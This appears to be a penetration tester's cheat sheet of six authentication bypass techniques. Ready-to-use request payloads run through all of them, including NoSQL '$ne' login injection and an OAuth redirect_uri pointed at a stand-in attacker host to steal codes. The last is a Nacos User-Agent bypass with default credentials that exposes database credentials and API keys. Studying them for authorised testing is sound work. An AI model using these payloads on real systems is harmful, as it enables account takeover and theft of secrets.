# Unusual Authentication Bypass Techniques

## Overview

Auth bypass beyond SQLi/brute-force. Patterns: refresh token endpoint misconfigs, SSO redirect URI weaknesses, JSON type confusion, UI vs API policy gaps, HTTP method overrides, product-specific bypass headers.

---

## Technique 1: Refresh Token Endpoint Misconfiguration

- App uses Bearer auth with `/refresh/tokenlogin`
- Endpoint requires `Authorization: Bearer <token>` AND `username` in body
- **Bug:** Deleting Authorization header + changing `username` creates valid token for ANY username
- **Impact:** Unauth user generates auth tokens for any account

```
POST /refresh/tokenlogin
# Remove Authorization header
# Body:
{"username": "victim@example.com"}
# Response: {"token": "valid_token_for_victim"}
```

**Testing:** ID refresh/token-renewal endpoints. Remove/empty Authorization, supply arbitrary username. Valid token returned → endpoint not validating identity before issuing creds.

---

## Technique 2: Improper SSO Configuration — Unvalidated redirect_uri

- `redirect_uri` not validated server-side
- After IdP auth, code redirected to attacker URI → capture code, exchange for session

```
# Original:
GET /oauth/authorize?redirect_uri=https://internal.target.example.com/callback

# Modified:
GET /oauth/authorize?redirect_uri=https://attacker.com/steal
```

**Testing:** Intercept OAuth authorization. Modify `redirect_uri` to attacker domain. Complete SSO. Observe if code delivered to modified URI.

---

## Technique 3: JSON Type Confusion (NoSQL Injection via Object)

Login endpoint accepting JSON: substitute object for password string → NoSQL operator injection:

```json
{"username": "admin", "password": {"$ne": null}}
```

If MongoDB/NoSQL backend, `$ne: null` matches any non-null password → bypass auth for any username.

**Testing:** Set `Content-Type: application/json`. Replace password with MongoDB query operator. Also test: `{"$gt": ""}`, `{"$regex": ".*"}`.

---

## Technique 4: Password Policy Bypass via Direct API Call

Reset flows enforce complexity on frontend form but not API:

```
POST /api/setpassword
{"password": "a"}  // Single character accepted by API even though form requires 8+
```

**Testing:** Skip form, POST directly to API with weak password. Accepted → policy is client-side only.

---

## Technique 5: HTTP Method Override

```
GET /admin/disable-2fa?_method=POST
# Or with header:
POST /admin/disable-2fa
X-HTTP-Method-Override: GET
```

Endpoints may have different auth/authz checks per method. Method override headers (`X-HTTP-Method-Override`, `X-Method-Override`, `_method` param) route around method-specific access controls.

**Testing:** For sensitive endpoints, test alt methods + override techniques.

---

## Technique 6: Nacos Authentication Bypass via User-Agent Header

**Product:** Nacos (dynamic service discovery/config platform)

**Vulnerability:** Requests with `User-Agent: Nacos-Server` skip auth checks.

```
GET /nacos/v1/auth/users?pageNo=1&pageSize=9&search=accurate
User-Agent: Nacos-Server
```

**Alternative:** Default creds `nacos/nacos` widely used on unpatched instances.

**Impact:** Full Nacos dashboard access:
- Service registry (internal microservice addresses/ports)
- Config files (DB creds, API keys, internal secrets)
- Modify service configs in production

**Testing:** When Nacos discovered, try `Nacos-Server` UA before credential attacks. Nacos commonly exposed internally + integrated into CI/CD → lateral movement.
